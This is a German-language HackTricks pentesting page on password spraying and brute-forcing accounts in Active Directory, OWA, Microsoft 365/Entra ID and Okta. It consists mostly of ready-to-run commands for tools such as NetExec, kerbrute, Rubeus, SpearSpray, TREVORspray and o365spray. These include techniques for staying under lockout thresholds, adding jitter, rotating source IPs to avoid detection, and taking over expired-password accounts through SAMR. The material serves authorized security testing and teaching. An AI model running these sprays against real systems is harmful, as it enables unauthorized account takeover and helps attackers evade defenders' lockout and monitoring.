# <span class="translation-source-anchor" id="password-spraying--brute-force"></span>Passwort-Spraying / Brute-Force

{{#include ../../banners/hacktricks-training.md}}


## <span class="translation-source-anchor" id="password-spraying"></span>**Passwort-Spraying**

Sobald du mehrere **gültige Benutzernamen** gefunden hast, kannst du bei jedem der entdeckten Benutzer die **gängigsten Passwörter** ausprobieren (beachte dabei die Passwortrichtlinie der Umgebung).\
Die **Mindestlänge** eines **Passworts** beträgt **standardmäßig** **7**.

Listen mit gängigen Benutzernamen können ebenfalls nützlich sein: [https://github.com/insidetrust/statistically-likely-usernames](https://github.com/insidetrust/statistically-likely-usernames)

Beachte, dass du **einige Konten sperren könntest, wenn du mehrere falsche Passwörter ausprobierst** (standardmäßig mehr als 10).

### <span class="translation-source-anchor" id="passwort-policy-abrufen"></span><span class="translation-source-anchor" id="get-password-policy"></span>Passwortrichtlinie abrufen

Wenn du Zugangsdaten eines Benutzers oder eine Shell als Domänenbenutzer hast, kannst du **die Passwortrichtlinie abrufen mit**:

```bash
# From Linux
crackmapexec <IP> -u 'user' -p 'password' --pass-pol

enum4linux -u 'username' -p 'password' -P <IP>

rpcclient -U "" -N 10.10.10.10;
rpcclient $>querydominfo

ldapsearch -h 10.10.10.10 -x -b "DC=DOMAIN_NAME,DC=LOCAL" -s sub "*" | grep -m 1 -B 10 pwdHistoryLength

# From Windows
net accounts

(Get-DomainPolicy)."SystemAccess" #From powerview
```

### <span class="translation-source-anchor" id="exploitation-von-linux-oder-allen"></span><span class="translation-source-anchor" id="exploitation-from-linux-or-all"></span>Ausnutzung von Linux (oder allen)

- Mit **crackmapexec:**

```bash
crackmapexec smb <IP> -u users.txt -p passwords.txt
# Local Auth Spray (once you found some local admin pass or hash)
## --local-auth flag indicate to only try 1 time per machine
crackmapexec smb --local-auth 10.10.10.10/23 -u administrator -H 10298e182387f9cab376ecd08491764a0 | grep +
```

- Verwendung von **NetExec (CME-Nachfolger)** für gezieltes, unauffälliges Passwort-Spraying über SMB/WinRM:

```bash
# Optional: generate a hosts entry to ensure Kerberos FQDN resolution
netexec smb <DC_IP> --generate-hosts-file hosts && cat hosts /etc/hosts | sudo sponge /etc/hosts

# Spray a single candidate password against harvested users over SMB
netexec smb <DC_FQDN> -u users.txt -p 'Password123!' \
  --continue-on-success --no-bruteforce --shares

# Validate a hit over WinRM (or use SMB exec methods)
netexec winrm <DC_FQDN> -u <username> -p 'Password123!' -x "whoami"

# Tip: sync your clock before Kerberos-based auth to avoid skew issues
sudo ntpdate <DC_FQDN>
```

- Mit [**kerbrute**](https://github.com/ropnop/kerbrute) (Go)

```bash
# Password Spraying
./kerbrute_linux_amd64 passwordspray -d lab.ropnop.com [--dc 10.10.10.10] domain_users.txt Password123
# Brute-Force
./kerbrute_linux_amd64 bruteuser -d lab.ropnop.com [--dc 10.10.10.10] passwords.lst thoffman
```

- [**spray**](https://github.com/Greenwolf/Spray) _**(Sie können die Anzahl der Versuche angeben, um Kontosperrungen zu vermeiden):**_<sup>[[3]](#references)</sup>

```bash
spray.sh -smb <targetIP> <usernameList> <passwordList> <AttemptsPerLockoutPeriod> <LockoutPeriodInMinutes> <DOMAIN>
```

- Mit [**kerbrute**](https://github.com/TarlogicSecurity/kerbrute) (Python) – NICHT EMPFOHLEN, FUNKTIONIERT MANCHMAL NICHT<sup>[[2]](#references)</sup>

```bash
python kerbrute.py -domain jurassic.park -users users.txt -passwords passwords.txt -outputfile jurassic_passwords.txt
python kerbrute.py -domain jurassic.park -users users.txt -password Password123 -outputfile jurassic_passwords.txt
```

- Mit dem Modul `scanner/smb/smb_login` von **Metasploit**:

![Password Spraying – Brute-Force: Mit dem Modul scanner/smb/smb login von Metasploit](<../../images/image (745).png>)

- Mit **rpcclient**:<sup>[[6]](#references)</sup>

```bash
# https://www.blackhillsinfosec.com/password-spraying-other-fun-with-rpcclient/
for u in $(cat users.txt); do
    rpcclient -U "$u%Welcome1" -c "getusername;quit" 10.10.10.10 | grep Authority;
done
```

#### <span class="translation-source-anchor" id="from-windows"></span>Von Windows

- Mit einer [Rubeus](https://github.com/Zer1t0/Rubeus)-Version mit dem brute-Modul:

```bash
# with a list of users
.\Rubeus.exe brute /users:<users_file> /passwords:<passwords_file> /domain:<domain_name> /outfile:<output_file>

# check passwords for all users in current domain
.\Rubeus.exe brute /passwords:<passwords_file> /outfile:<output_file>
```

- Mit [**Invoke-DomainPasswordSpray**](https://github.com/dafthack/DomainPasswordSpray/blob/master/DomainPasswordSpray.ps1) (Es kann standardmäßig Benutzer aus der Domäne generieren, die Kennwortrichtlinie der Domäne abrufen und die Anzahl der Versuche entsprechend begrenzen):<sup>[[4]](#references)</sup>

```bash
Invoke-DomainPasswordSpray -UserList .\users.txt -Password 123456 -Verbose
```

- Mit [**Invoke-SprayEmptyPassword.ps1**](https://github.com/S3cur3Th1sSh1t/Creds/blob/master/PowershellScripts/Invoke-SprayEmptyPassword.ps1)

```
Invoke-SprayEmptyPassword
```

### <span class="translation-source-anchor" id="password-must-change-at-next-logon-konten-identifizieren-und-übernehmen-samr"></span><span class="translation-source-anchor" id="identify-and-take-over-password-must-change-at-next-logon-accounts-samr"></span>„Passwort muss bei der nächsten Anmeldung geändert werden“-Konten identifizieren und übernehmen (SAMR)

Eine geräuscharme Technik besteht darin, ein harmloses/leeres Passwort zu sprühen und Konten abzufangen, die STATUS_PASSWORD_MUST_CHANGE zurückgeben. Dies weist darauf hin, dass das Passwort zwangsweise abgelaufen ist und ohne Kenntnis des alten Passworts geändert werden kann.<sup>[[9]](#references)[[10]](#references)</sup>

Ablauf:
- Benutzer aufzählen (RID-Brute-Force über SAMR), um die Zielliste zu erstellen:

{{#ref}}
../../network-services-pentesting/pentesting-smb/rpcclient-enumeration.md
{{#endref}}

```bash
# NetExec (null/guest) + RID brute to harvest users
netexec smb <dc_fqdn> -u '' -p '' --rid-brute | awk -F'\\\\| ' '/SidTypeUser/ {print $3}' > users.txt
```

- Teste ein leeres Passwort per Password Spraying und fahre bei Treffern fort, um Konten zu erfassen, deren Passwort bei der nächsten Anmeldung geändert werden muss:

```bash
# Will show valid, lockout, and STATUS_PASSWORD_MUST_CHANGE among results
netexec smb <DC.FQDN> -u users.txt -p '' --continue-on-success
```

- Für jeden Treffer das Passwort über SAMR mit dem Modul von NetExec ändern (kein altes Passwort erforderlich, wenn „must change“ gesetzt ist):

```bash
# Strong complexity to satisfy policy
env NEWPASS='P@ssw0rd!2025#' ; \
netexec smb <DC.FQDN> -u <User> -p '' -M change-password -o NEWPASS="$NEWPASS"

# Validate and retrieve domain password policy with the new creds
netexec smb <DC.FQDN> -u <User> -p "$NEWPASS" --pass-pol
```

Betriebshinweise:
- Stelle sicher, dass die Uhr deines Hosts mit der des DC synchronisiert ist, bevor du Kerberos-basierte Operationen ausführst: `sudo ntpdate <dc_fqdn>`.
- Ein [+] ohne (Pwn3d!) in einigen Modulen (z. B. RDP/WinRM) bedeutet, dass die Anmeldedaten gültig sind, das Konto aber keine interaktiven Anmelderechte besitzt.

## <span class="translation-source-anchor" id="brute-force"></span>Brute-Force-Angriff

```bash
legba kerberos --target 127.0.0.1 --username admin --password wordlists/passwords.txt --kerberos-realm example.org
```

### <span class="translation-source-anchor" id="kerberos-pre-auth-spraying-mit-ldap-targeting-und-pso-bewusstem-throttling-spearspray"></span><span class="translation-source-anchor" id="kerberos-pre-auth-spraying-with-ldap-targeting-and-pso-aware-throttling-spearspray"></span>Kerberos-Passwort-Spraying mit LDAP-Targeting und PSO-bewusster Drosselung (SpearSpray)

Passwort-Spraying auf Basis der Kerberos-Vorauthentifizierung erzeugt weniger Rauschen als Versuche mit SMB/NTLM/LDAP-Bindungen und entspricht den AD-Sperrrichtlinien besser. SpearSpray kombiniert LDAP-gesteuertes Targeting, eine Pattern-Engine und Richtlinienbewusstsein (Domänenrichtlinie + PSOs + badPwdCount-Puffer), um präzise und sicher zu sprühen. Außerdem kann es kompromittierte Principals in Neo4j markieren, um die Pfadfindung mit BloodHound zu unterstützen.<sup>[[1]](#references)</sup>

Wichtige Ideen:
- LDAP-Benutzerermittlung mit Paging und LDAPS-Unterstützung, optional mit benutzerdefinierten LDAP-Filtern.
- Filterung unter Berücksichtigung der Domänen-Sperrrichtlinie und von PSOs, um einen konfigurierbaren Versuchspuffer (Schwellenwert) einzuhalten und das Sperren von Benutzern zu vermeiden.
- Kerberos-Vorauthentifizierungsvalidierung mithilfe schneller gssapi-Bindings (erzeugt auf DCs die Ereignisse 4768/4771 statt 4625).
- Musterbasierte passwortgenerierung pro Benutzer mit Variablen wie Namen und zeitlichen Werten, die aus dem pwdLastSet jedes Benutzers abgeleitet werden.
- Durchsatzsteuerung mit Threads, Jitter und maximalen Anfragen pro Sekunde.
- Optionale Neo4j-Integration, um übernommene Benutzer für BloodHound zu markieren.

Grundlegende Verwendung und Ermittlung:

```bash
# List available pattern variables
spearspray -l

# Basic run (LDAP bind over TCP/389)
spearspray -u pentester -p Password123 -d fabrikam.local -dc dc01.fabrikam.local

# LDAPS (TCP/636)
spearspray -u pentester -p Password123 -d fabrikam.local -dc dc01.fabrikam.local --ssl
```

Zielauswahl und Musterkontrolle:

```bash
# Custom LDAP filter (e.g., target specific OU/attributes)
spearspray -u pentester -p Password123 -d fabrikam.local -dc dc01.fabrikam.local \
  -q "(&(objectCategory=person)(objectClass=user)(department=IT))"

# Use separators/suffixes and an org token consumed by patterns via {separator}/{suffix}/{extra}
spearspray -u pentester -p Password123 -d fabrikam.local -dc dc01.fabrikam.local -sep @-_ -suf !? -x ACME
```

Stealth- und Sicherheitskontrollen:

```bash
# Control concurrency, add jitter, and cap request rate
spearspray -u pentester -p Password123 -d fabrikam.local -dc dc01.fabrikam.local -t 5 -j 3,5 --max-rps 10

# Leave N attempts in reserve before lockout (default threshold: 2)
spearspray -u pentester -p Password123 -d fabrikam.local -dc dc01.fabrikam.local -thr 2
```

Neo4j/BloodHound-Anreicherung:

```bash
spearspray -u pentester -p Password123 -d fabrikam.local -dc dc01.fabrikam.local -nu neo4j -np bloodhound --uri bolt://localhost:7687
```

Übersicht über das Pattern-System (patterns.txt):

```text
# Example templates consuming per-user attributes and temporal context
{name}{separator}{year}{suffix}
{month_en}{separator}{short_year}{suffix}
{season_en}{separator}{year}{suffix}
{samaccountname}
{extra}{separator}{year}{suffix}
```

Verfügbare Variablen sind:
- {name}, {samaccountname}
- Zeitliche Angaben aus dem pwdLastSet (oder whenCreated) jedes Benutzers: {year}, {short_year}, {month_number}, {month_en}, {season_en}
- Hilfsvariablen für die Zusammensetzung und ein Organisations-Token: {separator}, {suffix}, {extra}

Betriebshinweise:
- Bevorzugt den PDC-Emulator mit -dc abfragen, um die maßgeblichsten Informationen zu badPwdCount und Richtlinien zu erhalten.
- badPwdCount wird beim nächsten Versuch nach Ablauf des Beobachtungszeitraums zurückgesetzt; verwendet Schwellenwerte und zeitliche Abstände, um auf Nummer sicher zu gehen.
- Kerberos-Pre-Auth-Versuche erscheinen in der DC-Telemetrie als 4768/4771; verwendet Jitter und Rate-Limiting, um unauffällig zu bleiben.

> Tipp: SpearSpray verwendet standardmäßig eine LDAP-Seitengröße von 200; passt sie bei Bedarf mit -lps an.

## Outlook Web Access

Es gibt mehrere Tools für P**asswort-Spraying gegen Outlook**.

- Mit [MSF Owa_login](https://www.rapid7.com/db/modules/auxiliary/scanner/http/owa_login/)
- Mit [MSF Owa_ews_login](https://www.rapid7.com/db/modules/auxiliary/scanner/http/owa_ews_login/)
- Mit [Ruler](https://github.com/sensepost/ruler) (zuverlässig!)<sup>[[5]](#references)</sup>
- Mit [DomainPasswordSpray](https://github.com/dafthack/DomainPasswordSpray) (Powershell)
- Mit [MailSniper](https://github.com/dafthack/MailSniper) (Powershell)

Um eines dieser Tools zu verwenden, benötigt ihr eine Benutzerliste und ein Passwort oder eine kleine Liste von Passwörtern zum Sprühen.

```bash
./ruler-linux64 --domain reel2.htb -k brute --users users.txt --passwords passwords.txt --delay 0 --verbose
    [x] Failed: larsson:Summer2020
    [x] Failed: cube0x0:Summer2020
    [x] Failed: a.admin:Summer2020
    [x] Failed: c.cube:Summer2020
    [+] Success: s.svensson:Summer2020
```

## Microsoft 365 / Entra ID

Beim Passwort-Spraying in der Cloud solltest du zuerst feststellen, ob der Tenant **managed**, **federated** oder **hybrid** ist, da sich der Endpunkt und das Sperrverhalten von denen bei lokalem AD unterscheiden können. In Microsoft Entra verändert **Smart Lockout**, wie wiederholte Versuche das Sperrkontingent aufbrauchen:<sup>[[7]](#references)</sup>

- Die Wiederholung **desselben falschen Passworts** lässt den Sperrzähler nicht weiter ansteigen, aber das Ausprobieren **neuer Kandidaten** schon.
- **Vertraute** und **unvertraute** Standorte haben **separate** Zähler.
- Tenants, die **Pass-through authentication (PTA)** verwenden, profitieren nicht von der Nachverfolgung von Hashes falscher Passwörter. Behandle sie daher eher wie klassische Ziele, bei denen die Sperre zu beachten ist.

In der Praxis solltest du pro Runde **ein Passwort** ausprobieren, zwischen den Runden ausreichend Zeit verstreichen lassen und Tools bevorzugen, die den tatsächlichen Authentifizierungsablauf des Tenants ermitteln können, bevor sie Passwörter ausprobieren.

- Mit [**TREVORspray**](https://github.com/blacklanternsecurity/TREVORspray) kannst du den Tenant erkunden, den `token_endpoint` ermitteln, `msol`/`adfs`/`owa`/`okta` für Passwort-Spraying verwenden und den Datenverkehr über mehrere Egress-IP-Adressen leiten:

```bash
# Enumerate tenant info, autodiscover, and the token endpoint
trevorspray --recon corp.com

# Spray against the discovered token endpoint with delay/jitter
trevorspray -u users.txt -p 'Winter2025!' \
  --url https://login.windows.net/<tenant-id>/oauth2/token \
  --delay 5 --jitter 3 --lockout-delay 60

# Round-robin between multiple SSH egress points
trevorspray -u users.txt -p 'Winter2025!' \
  --url https://login.windows.net/<tenant-id>/oauth2/token \
  --ssh root@1.2.3.4 root@4.3.2.1 --delay 5
```

- Mit [**Spray365**](https://github.com/MarkoH17/Spray365) kannst du einen fortsetzbaren **Ausführungsplan** vorab erstellen, die Authentifizierungsreihenfolge randomisieren und eine **Mindestverzögerung pro Benutzer** festlegen, um außerhalb des Sperrfensters zu bleiben:

```bash
# Generate a plan with shuffled auth order and a per-user minimum delay
python3 spray365.py generate normal -ep plan.s365 -d corp.com \
  -u users.txt -pf passwords.txt --delay 30 -mD 1800 \
  -S -rUA

# Execute the plan and abort after observing several lockouts
python3 spray365.py spray -ep plan.s365 -l 5
```

- Mit [**o365spray**](https://github.com/0xZDH/o365spray) kannst du den Mandanten überprüfen, Benutzer mit Modulen wie `onedrive` aufzählen und über `oauth2` oder `adfs` Password Spraying durchführen, wobei du **einen Versuch pro Benutzer** innerhalb jedes Sperrfensters einhältst. Wenn du bereits über eine FireProx-API verfügst, übergib sie mit `--proxy-url`, um die Quell-IP-Adressen zu verteilen:

```bash
o365spray --validate --domain corp.com
o365spray --enum -U users.txt --domain corp.com --enum-module onedrive
o365spray --spray -U valid.txt -P passwords.txt --count 1 --lockout 15 --domain corp.com
```

Auch die Tradecraft von Operatoren hat sich in letzter Zeit zunehmend in Richtung **verteiltes Cloud-Spraying** entwickelt. [**TeamFiltration**](https://github.com/Flangvik/TeamFiltration) unterstützt Zeitfenster, das Mischen von Passwörtern, ADFS-/M365-Spraying und die automatische Exfiltration nach der Authentifizierung. Bei jüngstem Missbrauch in der Praxis kamen außerdem **Microsoft-Teams-API**-Kontenaufzählung und **AWS-Regionenrotation** zum Einsatz, um Spraying-Wellen über mehrere Quellregionen zu verteilen.<sup>[[8]](#references)</sup>

## Google

- [https://github.com/ustayready/CredKing/blob/master/credking.py](https://github.com/ustayready/CredKing/blob/master/credking.py)

## Okta

- [https://github.com/ustayready/CredKing/blob/master/credking.py](https://github.com/ustayready/CredKing/blob/master/credking.py)
- [https://github.com/Rhynorater/Okta-Password-Sprayer](https://github.com/Rhynorater/Okta-Password-Sprayer)
- [https://github.com/knavesec/CredMaster](https://github.com/knavesec/CredMaster)

## <span class="translation-source-anchor" id="referenzen"></span><span class="translation-source-anchor" id="references"></span>Quellen

- [1] [SpearSpray – Verbessern Sie Ihr Active-Directory-Passwort-Spraying mit Benutzerinformationen](https://github.com/sikumy/spearspray)
- [2] [TarlogicSecurity/kerbrute – Kerberos-Brute-Forcing mit Impacket (Python)](https://github.com/TarlogicSecurity/kerbrute)
- [3] [Spray – Ein Passwort-Spraying-Tool für Active-Directory-Anmeldedaten](https://github.com/Greenwolf/Spray)
- [4] [Active-Directory-Passwort-Spraying](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/active-directory-password-spraying)
- [5] [Passwort-Spraying auf Outlook Web Access: Remote Shell](https://www.ired.team/offensive-security/initial-access/password-spraying-outlook-web-access-remote-shell)
- [6] [Passwort-Spraying und andere Spielereien mit RPCCLIENT](https://www.blackhillsinfosec.com/?p=5296)
- [7] [Microsoft Entra Smart Lockout](https://learn.microsoft.com/en-us/entra/identity/authentication/howto-password-smart-lockout)
- [8] [Proofpoint: Angreifer starten TeamFiltration: Kampagne zur Kontoübernahme](https://www.proofpoint.com/us/blog/threat-insight/attackers-unleash-teamfiltration-account-takeover-campaign)
- [9] [HTB Sendai – 0xdf: vom Spraying über gMSA zu DA/SYSTEM](https://0xdf.gitlab.io/2025/08/28/htb-sendai.html)
- [10] [HTB: Baby — Anonymes LDAP → Passwort-Spraying → SeBackupPrivilege → Domain Admin](https://0xdf.gitlab.io/2025/09/19/htb-baby.html)

{{#include ../../banners/hacktricks-training.md}}
